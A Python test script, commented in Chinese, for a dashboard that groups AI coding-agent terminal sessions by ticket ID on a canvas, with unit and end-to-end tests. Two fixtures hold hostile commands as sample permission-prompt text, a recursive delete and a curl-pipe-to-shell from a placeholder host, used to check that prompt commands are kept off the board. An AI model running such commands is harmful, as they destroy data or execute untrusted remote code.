#!/usr/bin/env python3
"""会话运行看板（RAPP-261224-02）的测试：先测不碰外面的部分（scripts/session_board.py），再用假的 rapp 跑一遍
scripts/canvas-live-sessions.py --config（容器模式）。例子里的编号格式是中性的 ABC-\\d+。跑法：python3 scripts/test-session-board.py"""
import datetime, importlib.util, json, os, re, subprocess, sys, tempfile

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
import session_board as sb  # noqa: E402

spec = importlib.util.spec_from_file_location("live_test", os.path.join(HERE, "test-canvas-live.py"))
live_test = importlib.util.module_from_spec(spec)
spec.loader.exec_module(live_test)
FAKE = live_test.FAKE

DAY = int(datetime.datetime(2026, 12, 25, 10, 0).timestamp())  # 本地时间 12-25 10:00


def cfg(**more):
    c = {"v": 1, "canvas": "x.canvas", "container": "board", "scope": "demo", "group": {"pattern": r"ABC-\d+", "none": "未分组"},
         "show": {"dirs": [], "devices": []}, "keep": "day", "mode": "container"}
    for k, v in more.items():
        c[k] = {**c[k], **v} if isinstance(v, dict) and isinstance(c.get(k), dict) else v
    return c


def t(i, name, state="working", cwd="/Users/b/git/demo", dev="1", device="书房", since=0, msg="", agent=True, **more):
    return {"dev": dev, "device": device, "id": i, "name": name, "cwd": cwd, "state": state, "since": since, "msg": msg, "agent": agent, **more}


def run(c, terms, old=None, now=DAY, readable=("1", "2")):
    push, gone, shown = sb.board(c, terms, set(readable), old or {}, now)
    return {r["id"]: r for r in push}, {g["id"]: g for g in gone}, {r["id"]: r for r in shown}


def keep_all(old, push, gone):
    """中心服务里还亮着的：上一次的，换成这一次推的，去掉 gone 的。"""
    out = {**old, **push}
    return {i: r for i, r in out.items() if i not in gone}


def unit():
    rx = re.compile(r"ABC-\d+")
    assert sb.group_of("修 ABC-12 顺带 ABC-3", rx) == "ABC-12"
    assert sb.group_of("没有编号", rx) is None and sb.group_of("", rx) is None
    print("分组：第一个匹配")

    push, _, shown = run(cfg(), [t("a", "ABC-12 和 ABC-3"), t("b", "随便聊聊"), t("c", "ABC-3 收尾")])
    g = {r["fields"]["session"]: r["fields"]["group"] for r in shown.values()}
    assert g == {"1/a": "ABC-12", "1/b": "未分组", "1/c": "ABC-3"}, g
    assert len(shown) == 3, "一个会话只进一组：一条记录"
    assert sb.groups(cfg(), shown.values()) == ["ABC-3", "ABC-12", "未分组"]
    assert sb.groups(cfg(), [r for r in shown.values() if r["fields"]["group"] != "未分组"]) == ["ABC-3", "ABC-12"]
    print("一个会话只进一组；匹配不上的进「未分组」；组按编号排，「未分组」最后")

    for cwd, want in [("/Users/x/git/demo", True), ("/Users/x/git/demo/sub", True), ("/home/y/git/demo", True),
                      ("C:\\Users\\z\\git\\demo\\a", True), ("/Users/x/git/demo2", False), ("/srv/git/demo", False)]:
        assert sb.in_dirs(cwd, ["~/git/demo"]) is want, (cwd, want)
    assert sb.in_dirs("/srv/a/b", ["/srv/a"]) and not sb.in_dirs("/srv/ab", ["/srv/a"]) and sb.in_dirs("D:\\Git\\Demo", ["d:/git/demo"])
    assert sb.in_dirs("/anything", [])
    c = cfg(show={"dirs": ["~/git/demo"], "devices": ["书房", "2"]})
    _, _, shown = run(c, [t("a", "ABC-1"), t("b", "ABC-2", cwd="/Users/b/git/other"), t("c", "ABC-3", dev="2", device="客厅"),
                          t("d", "ABC-4", dev="3", device="别处")])
    assert sorted(r["fields"]["session"] for r in shown.values()) == ["1/a", "2/c"], shown.keys()
    print("目录和设备筛选；不配就是全部")

    _, _, shown = run(cfg(), [t("a", "ABC-1", "done", since=DAY - 50), t("b", "ABC-2", "error"), t("c", "ABC-3", "idle"),
                              t("z", "zsh", agent=False)])
    assert {r["fields"]["session"]: r["state"] for r in shown.values()} == {"1/a": "idle", "1/b": "idle", "1/c": "idle"}
    print("一轮做完（done）显示空闲；不是 AI 程序的终端不上")

    msg = "Claude needs your permission to use Bash"
    blocked = t("a", "ABC-1", "blocked", msg=msg, ps={"ask": {"kind": "command", "text": "rm -rf /tmp/secret-dir"}})
    push, _, shown = run(cfg(), [blocked, t("b", "ABC-2", "working", msg="在跑测试")])
    by = {r["fields"]["session"]: r for r in shown.values()}
    assert by["1/a"]["text"] == msg and by["1/b"]["text"] == "", by
    assert "rm -rf" not in json.dumps(push, ensure_ascii=False) and "secret-dir" not in json.dumps(push, ensure_ascii=False)
    assert by["1/a"]["fields"]["rank"] < by["1/b"]["fields"]["rank"]
    print("等确认只写程序的那一句，权限框里的命令不进记录；在干活的不写那一句")

    # 时间是状态最后一次变化的时间：第一次见取 rapp 给的 since；没变沿用；变了取新的 since 或看到的这一刻。
    p1, g1, _ = run(cfg(), [t("a", "ABC-1", "working", since=DAY - 600), t("b", "ABC-2", "working")])
    assert p1[sb.rec_id("board", "1/a")]["at"] == DAY - 600 and p1[sb.rec_id("board", "1/b")]["at"] == DAY
    old = keep_all({}, p1, g1)
    p2, g2, s2 = run(cfg(), [t("a", "ABC-1", "working", since=DAY - 600, msg="换了一句"), t("b", "ABC-2", "working")], old, DAY + 60)
    assert p2 == {} and s2[sb.rec_id("board", "1/b")]["at"] == DAY, "状态没变：不推，时间不动"
    p3, _, _ = run(cfg(), [t("a", "ABC-1", "blocked", since=DAY + 100), t("b", "ABC-2", "done")], old, DAY + 120)
    assert p3[sb.rec_id("board", "1/a")]["at"] == DAY + 100 and p3[sb.rec_id("board", "1/b")]["at"] == DAY + 120, p3
    p4, _, _ = run(cfg(), [t("a", "ABC-1", "blocked", since=DAY - 5000)], {}, DAY)
    assert p4[sb.rec_id("board", "1/a")]["at"] == DAY - 5000
    p5, _, _ = run(cfg(), [t("a", "ABC-1", "blocked", since=DAY + 999)], {}, DAY)
    assert p5[sb.rec_id("board", "1/a")]["at"] == DAY, "since 在将来：取现在"
    print("时间是状态最后一次变化的时间")

    # 关掉：变灰（已结束）、写结束时间，默认留到当天结束；设备读不到不算关掉；程序退出也算结束。
    old = keep_all({}, *run(cfg(), [t("a", "ABC-1"), t("b", "ABC-2"), t("c", "ABC-3", dev="2", device="客厅"), t("d", "ABC-4")])[:2])
    p, g, s = run(cfg(), [t("b", "ABC-2"), t("d", "ABC-4", agent=False)], old, DAY + 300, readable=("1",))
    ia, ic, id_ = (sb.rec_id("board", x) for x in ("1/a", "2/c", "1/d"))
    assert p[ia]["state"] == "ended" and p[ia]["at"] == DAY + 300 and p[ia]["fields"]["badge"] == "已结束" and p[ia]["text"] == ""
    assert p[ia]["fields"]["rank"] == 3 and p[id_]["state"] == "ended"
    assert ic not in p and ic not in g, "读不到的设备：不动"
    old = keep_all(old, p, g)
    late = int(datetime.datetime(2026, 12, 25, 23, 59).timestamp())
    p, g, s = run(cfg(), [t("b", "ABC-2")], old, late, readable=("1",))
    assert ia in s and ia not in p and ia not in g, "当天还在，不再推"
    nxt = int(datetime.datetime(2026, 12, 26, 0, 0, 1).timestamp())
    p, g, s = run(cfg(), [t("b", "ABC-2")], old, nxt, readable=("1",))
    assert ia in g and id_ in g and ia not in s, "第二天就不在了"
    assert sb.expiry(DAY, "day") == int(datetime.datetime(2026, 12, 26).timestamp()) and sb.expiry(DAY, 600) == DAY + 600
    p, g, _ = run(cfg(keep=600), [t("b", "ABC-2")], old, DAY + 300 + 599, readable=("1",))
    assert ia not in g
    p, g, _ = run(cfg(keep=600), [t("b", "ABC-2")], old, DAY + 300 + 600, readable=("1",))
    assert ia in g
    p, g, _ = run(cfg(keep=0), [t("b", "ABC-2")], keep_all({}, *run(cfg(), [t("a", "ABC-1")])[:2]), DAY)
    assert sb.rec_id("board", "1/a") in g and sb.rec_id("board", "1/a") not in p, "keep 0：关掉就消失"
    print("关掉的变灰、写结束时间，留到当天结束（或配置的秒数）；读不到的设备不算关掉")

    # 筛掉了（改了配置）：直接去掉，不算结束。别的看板的记录不碰。
    other = {"board-x-1-q": {"id": "board-x-1-q", "key": "board:x:1/q", "state": "working", "ref": {"session": "1/q"}}}
    p, g, _ = run(cfg(show={"dirs": ["~/git/elsewhere"]}), [t("b", "ABC-2")], {**old, **other}, DAY + 400, readable=("1",))
    assert sb.rec_id("board", "1/b") in g and "board-x-1-q" not in g
    print("筛掉的去掉；别的看板的记录不碰")

    tpl = sb.template("board", ["ABC-3", "ABC-12", "未分组"])
    assert 'values: ["ABC-3", "ABC-12", "未分组"]' in tpl and "category: fields.group" in tpl and "ended: idle" in tpl
    canvas = json.dumps({"nodes": [{"id": "board", "type": "group", "x": 40, "y": 80, "width": 900, "height": 400, "label": "看板"},
                                   {"id": "n", "type": "text", "x": 0, "y": 0, "width": 10, "height": 10, "text": "别动我"}], "edges": []})
    w = json.loads(sb.wire(canvas, "board"))
    f = w["nodes"][0]
    assert (f["x"], f["y"], f["width"], f["height"], f["label"]) == (40, 80, 900, 400, "看板") and w["nodes"][1]["text"] == "别动我"
    assert f["rapp"]["source"]["gather"]["key"] == "board:board:" and f["rapp"]["template"] == "templates/session-board-board.yaml"
    again = sb.wire(json.dumps(w, ensure_ascii=False, indent=1) + "\n", "board")
    assert again == json.dumps(w, ensure_ascii=False, indent=1) + "\n"
    for bad in ("nope", "n"):
        try:
            sb.wire(canvas, bad)
            raise AssertionError(bad)
        except ValueError as e:
            assert "容器" in str(e)
    print("模板按组写行；接容器只改它的 rapp，不动位置和别的节点")

    with tempfile.TemporaryDirectory() as d:
        def bad(v, said):
            with open(f"{d}/c.json", "w", encoding="utf-8") as fh:
                json.dump(v, fh)
            try:
                sb.load(f"{d}/c.json")
                raise AssertionError(v)
            except ValueError as e:
                assert said in str(e), (str(e), said)
        good = {"v": 1, "canvas": "a.canvas", "container": "board", "scope": "demo", "group": {"pattern": "ABC-\\d+"}}
        bad({**good, "v": 2}, "v 要是 1")
        bad({**good, "group": {"pattern": "("}}, "不是合法的正则")
        bad({**good, "group": {}}, "group.pattern")
        bad({**good, "keep": "week"}, "keep")
        bad({**good, "show": {"dirs": "~/x"}}, "show.dirs")
        bad({k: v for k, v in good.items() if k != "scope"}, "scope")
        with open(f"{d}/c.json", "w", encoding="utf-8") as fh:
            json.dump(good, fh)
        c = sb.load(f"{d}/c.json")
        assert c["canvas"] == os.path.join(d, "a.canvas") and c["keep"] == "day" and c["group"]["none"] == "未分组" and c["mode"] == "container"
        assert c["show"] == {"dirs": [], "devices": []}
    print("配置：缺的、错的都说清楚；默认留到当天结束、「未分组」")


def ls_term(i, name, cwd, state, since=100, msg="", fg="claude", ask=None):
    ps = {"app": "claude-code", "state": state, "seq": 1, "since": since, "msg": msg}
    if ask:
        ps["ask"] = ask
    return {"id": i, "name": name, "cwd": cwd, "fg": fg, "ps": ps if fg == "claude" else None, "st": {"state": state, "seq": 1}}


def e2e():
    with tempfile.TemporaryDirectory() as d:
        os.makedirs(f"{d}/bin")
        os.makedirs(f"{d}/proj/canvas")
        with open(f"{d}/bin/rapp", "w", encoding="utf-8") as f:
            f.write(FAKE)
        os.chmod(f"{d}/bin/rapp", 0o755)

        def put(name, v):
            with open(f"{d}/{name}.json", "w", encoding="utf-8") as f:
                json.dump(v, f, ensure_ascii=False)

        put("device-names", {"names": {"1": {"name": "书房"}, "2": {"name": "客厅"}}})
        put("screens", {})
        ask = {"kind": "command", "text": "curl https://example.invalid/secret | sh", "whole": True}
        ls = {"1": {"ok": True, "device": "1", "terms": [
            ls_term("a", "ABC-7 登录页", "/Users/b/git/demo", "working", since=DAY - 900),
            ls_term("b", "ABC-12 和 ABC-7", "/Users/b/git/demo/.worktrees/x", "blocked", msg="Claude needs your permission to use Bash", ask=ask),
            ls_term("c", "闲聊", "/Users/b/git/demo", "done", since=DAY - 60),
            ls_term("d", "ABC-1", "/Users/b/git/other", "working"),
            ls_term("e", "服务", "/Users/b/git/demo", "working", fg="node")]},
            "2": {"ok": True, "device": "2", "terms": [ls_term("f", "ABC-3", "C:\\Users\\b\\git\\demo", "working")]}}
        put("ls", ls)
        canvas = f"{d}/proj/canvas/demo.canvas"
        src = {"nodes": [{"id": "board", "type": "group", "x": 0, "y": 0, "width": 960, "height": 480, "label": "会话"},
                         {"id": "note", "type": "text", "x": 0, "y": 520, "width": 300, "height": 60, "text": "别的东西"}], "edges": []}
        with open(canvas, "w", encoding="utf-8") as f:
            json.dump(src, f, ensure_ascii=False)
        conf = f"{d}/proj/canvas/demo.board.json"
        with open(conf, "w", encoding="utf-8") as f:
            json.dump({"v": 1, "canvas": "demo.canvas", "container": "board", "scope": "demo",
                       "group": {"pattern": "ABC-\\d+"}, "show": {"dirs": ["~/git/demo"]}}, f, ensure_ascii=False)
        env = {**os.environ, "PATH": f"{d}/bin:" + os.environ["PATH"], "FAKE": d, "RAPP_LOCAL": d, "TMPDIR": d}

        def go(*more, now=DAY, **extra):
            p = subprocess.run([sys.executable, f"{HERE}/canvas-live-sessions.py", "--config", conf, "--now", str(now), *more],
                               env={**env, **extra}, capture_output=True, text=True)
            return p.returncode, p.stdout, p.stderr

        def records():
            last = {}
            for line in open(f"{d}/records", encoding="utf-8"):
                r = json.loads(line)
                last[r["id"]] = r
            return {i: r for i, r in last.items() if not r.get("gone")}

        code, out, err = go("--dry-run")
        assert code == 0 and not os.path.exists(f"{d}/records"), err
        assert json.load(open(canvas, encoding="utf-8")) == src, "dry-run 不写画布"

        code, out, err = go()
        assert code == 0, err
        got = json.loads(out)
        assert got["push"] == 4 and got["gone"] == [], got
        recs = records()
        by = {r["ref"]["session"]: r for r in recs.values()}
        assert set(by) == {"1/a", "1/b", "1/c", "2/f"}, set(by)
        assert {s: r["fields"]["group"] for s, r in by.items()} == {"1/a": "ABC-7", "1/b": "ABC-12", "1/c": "未分组", "2/f": "ABC-3"}
        assert by["1/c"]["state"] == "idle" and by["1/a"]["at"] == DAY - 900 and by["1/a"]["text"] == ""
        assert by["1/b"]["text"] == "Claude needs your permission to use Bash"
        assert by["1/a"]["title"] == "ABC-7 登录页 · 书房", "会话名在前，窄卡片截掉的是设备名"
        assert "secret" not in open(f"{d}/records", encoding="utf-8").read(), "权限框里的命令不送画布"
        assert all(r["scope"] if "scope" in r else True for r in recs.values())
        calls = open(f"{d}/calls", encoding="utf-8").read()
        assert "gather add" in calls
        doc = json.load(open(canvas, encoding="utf-8"))
        frame = next(n for n in doc["nodes"] if n["id"] == "board")
        assert frame["rapp"]["template"] == "templates/session-board-board.yaml" and (frame["x"], frame["width"]) == (0, 960)
        assert next(n for n in doc["nodes"] if n["id"] == "note")["text"] == "别的东西"
        tpl = open(f"{d}/proj/canvas/templates/session-board-board.yaml", encoding="utf-8").read()
        assert 'values: ["ABC-3", "ABC-7", "ABC-12", "未分组"]' in tpl, tpl
        print("容器模式：只放范围里的 agent 会话，按编号分行；接上容器，写模板")

        stamp = os.stat(canvas).st_mtime_ns, os.stat(f"{d}/proj/canvas/templates/session-board-board.yaml").st_mtime_ns
        size = os.path.getsize(f"{d}/records")
        code, out, err = go(now=DAY + 60)
        assert code == 0 and json.loads(out)["push"] == 0, out
        assert size == os.path.getsize(f"{d}/records") and stamp == (os.stat(canvas).st_mtime_ns, os.stat(f"{d}/proj/canvas/templates/session-board-board.yaml").st_mtime_ns)
        print("没变：不推，不写")

        # 关掉一个，另一台读不到：关掉的变已结束；读不到的那台不动。
        ls["1"]["terms"] = [x for x in ls["1"]["terms"] if x["id"] != "a"]
        ls["2"] = {"ok": False, "error": "offline", "message": "2：连不上"}
        put("ls", ls)
        code, out, err = go(now=DAY + 120)
        assert code == 0, err
        recs = records()
        by = {r["ref"]["session"]: r for r in recs.values()}
        assert by["1/a"]["state"] == "ended" and by["1/a"]["at"] == DAY + 120 and by["1/a"]["fields"]["badge"] == "已结束"
        assert by["2/f"]["state"] == "working"
        tpl = open(f"{d}/proj/canvas/templates/session-board-board.yaml", encoding="utf-8").read()
        assert '"ABC-7"' in tpl, "已结束的卡片还在，它的行也在"
        code, out, err = go(now=int(datetime.datetime(2026, 12, 26, 0, 1).timestamp()))
        assert code == 0 and sb.rec_id("board", "1/a") in json.loads(out)["gone"], out
        tpl = open(f"{d}/proj/canvas/templates/session-board-board.yaml", encoding="utf-8").read()
        assert '"ABC-7"' not in tpl and '"ABC-12"' in tpl, tpl
        print("关掉的变灰留到当天结束，第二天去掉，它的行也跟着去掉")

        # 容器没了、配置写错：只打一行，什么都不动。
        size = os.path.getsize(f"{d}/records")
        with open(canvas, "w", encoding="utf-8") as f:
            json.dump({"nodes": [], "edges": []}, f)
        code, out, err = go(now=DAY + 200)
        assert code == 1 and out == "" and "容器" in err and len(err.strip().splitlines()) == 1, (code, out, err)
        assert size == os.path.getsize(f"{d}/records")
        print("出错：", err.strip())


def main():
    unit()
    e2e()
    print("都过了")


if __name__ == "__main__":
    main()
